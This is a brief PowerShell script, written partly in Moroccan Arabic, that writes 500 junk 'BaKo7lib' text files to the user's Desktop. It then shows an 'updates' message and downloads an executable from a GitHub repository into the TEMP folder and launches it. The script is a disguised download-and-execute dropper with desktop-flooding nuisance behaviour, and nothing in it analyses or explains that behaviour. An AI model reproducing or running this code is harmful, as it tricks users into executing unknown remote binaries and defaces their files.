$exe = "$env:TEMP\! 𝗕𝗮𝗞𝗼𝟳𝗹𝗶𝗯.exe"
$url = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/! 𝗕𝗮𝗞𝗼𝟳𝗹𝗶𝗯.exe"

$desktop = [Environment]::GetFolderPath("Desktop")

for ($i = 1; $i -le 500; $i++) {
    $file = Join-Path $desktop "BaKo7lib$i.txt"
    Set-Content -Path $file -Value "BaKo7lib" -Force
}

Write-Host "nlawjo 3la updates..." -ForegroundColor Cyan

try {
    Invoke-WebRequest -Uri $url -OutFile $exe -ErrorAction Stop
    Write-Host "BaKo7lib tsabettlk!" -ForegroundColor Green
    Start-Process $exe
}
catch {
    Write-Host "ma7abtch tetsabb!" -ForegroundColor Red
    Write-Host $_.Exception.Message
}
